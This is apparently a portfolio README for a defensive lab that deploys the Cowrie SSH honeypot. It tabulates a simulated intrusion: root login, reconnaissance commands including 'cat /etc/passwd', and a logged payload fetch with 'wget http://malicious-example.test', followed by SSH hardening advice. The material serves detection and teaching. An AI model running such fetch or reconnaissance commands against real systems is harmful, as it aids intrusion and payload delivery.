# 🛡️ Cowrie SSH Honeypot & Intrusion Telemetry Analysis Lab

A hands-on defensive cybersecurity lab deploying **Cowrie**, a medium-interaction SSH/Telnet honeypot, to safely capture, log, and analyze unauthorized access attempts, attacker reconnaissance commands, and malware download behavior in an isolated environment.

---

## 🎯 Project Objectives
- **Deploy an isolated SSH trap** listening on unprivileged port `2222` inside a dedicated Python virtual environment (`venv`) without exposing or risking the host operating system.
- **Capture structured security telemetry** (`cowrie.json` and TTY session recordings) during simulated brute-force authentication and post-exploitation reconnaissance.
- **Analyze attacker Tactics, Techniques, and Procedures (TTPs)** mapped to MITRE ATT&CK and recommend concrete Linux/SSH hardening controls.

---

## 🏗️ Lab Architecture
```text
[Simulated Attacker]  ──(SSH / Port 2222)──►  [Cowrie Medium-Interaction Honeypot]
                                                        │
                                        ┌───────────────┴───────────────┐
                                        ▼                               ▼
                            [Structured JSON Logs]            [TTY Session Replay]
                             (cowrie.json events)              (Full Keystroke Log)
```

---

## 📸 Telemetry Capture Preview
![Cowrie SSH Honeypot Telemetry Output](telemetry-demo.png)

---

## 🔍 Captured Attack Telemetry & Analysis

During a controlled intrusion simulation (`Session ID: 819dbea8e85c`), the honeypot captured the complete lifecycle of an unauthorized session:

| Timestamp (UTC) | Event ID | Observed Activity | MITRE ATT&CK Mapping |
| :--- | :--- | :--- | :--- |
| `15:46:37` | `cowrie.session.connect` | Initial TCP/SSH handshake (`SSH-2.0-OpenSSH_10.5`) | — |
| `15:47:16` | `cowrie.login.success` | Credential access (`root` / `admin`) | **T1078** – Valid Accounts / Brute Force |
| `15:48:30` | `cowrie.command.input` | System & user discovery (`whoami`, `id`, `uname -a`) | **T1082** – System Information Discovery |
| `15:48:30` | `cowrie.command.input` | Local account enumeration (`cat /etc/passwd`, `ps aux`) | **T1087.001** – Local Account Discovery |
| `15:48:30` | `cowrie.session.file_download.failed` | Attempted remote payload retrieval (`wget http://malicious-example.test`) | **T1105** – Ingress Tool Transfer |
| `15:48:30` | `cowrie.session.closed` | Session terminated after 112.6 seconds (`73.4s` TTY log recorded) | — |

> 📂 A full sanitized sample of the raw JSON telemetry can be inspected in [`samples/sample_telemetry.json`](samples/sample_telemetry.json).

---

## 🛡️ Defensive Hardening Recommendations
Based on the observed intrusion techniques, production Linux servers should implement the following controls:
1. **Disable Password Authentication:** Enforce key-based SSH authentication (`PasswordAuthentication no` in `/etc/ssh/sshd_config`) to eliminate credential brute-forcing.
2. **Restrict Root Login:** Set `PermitRootLogin no` so attackers cannot target the default `root` account directly.
3. **Automated Intrusion Prevention:** Deploy **Fail2Ban** or firewall rate-limiting to automatically block IPs after repeated failed login attempts.
4. **Network Segmentation & Egress Filtering:** Restrict outbound `wget`/`curl` traffic from sensitive servers to prevent unauthorized payload downloads.
5. **Centralized SIEM Forwarding:** Ship `cowrie.json` logs to a SIEM (such as **Wazuh** or **Splunk**) for real-time alerting on `cowrie.login.success` and `cowrie.session.file_download` events.

---

## 🛠️ Tech Stack
- **Honeypot Engine:** Cowrie (`v3.1.14`)
- **Environment:** Python Virtual Environment (`venv`), OpenSSH, JSON Logging
- **Skills Demonstrated:** Threat Detection, Log Analysis, Linux Security Hardening, MITRE ATT&CK Mapping
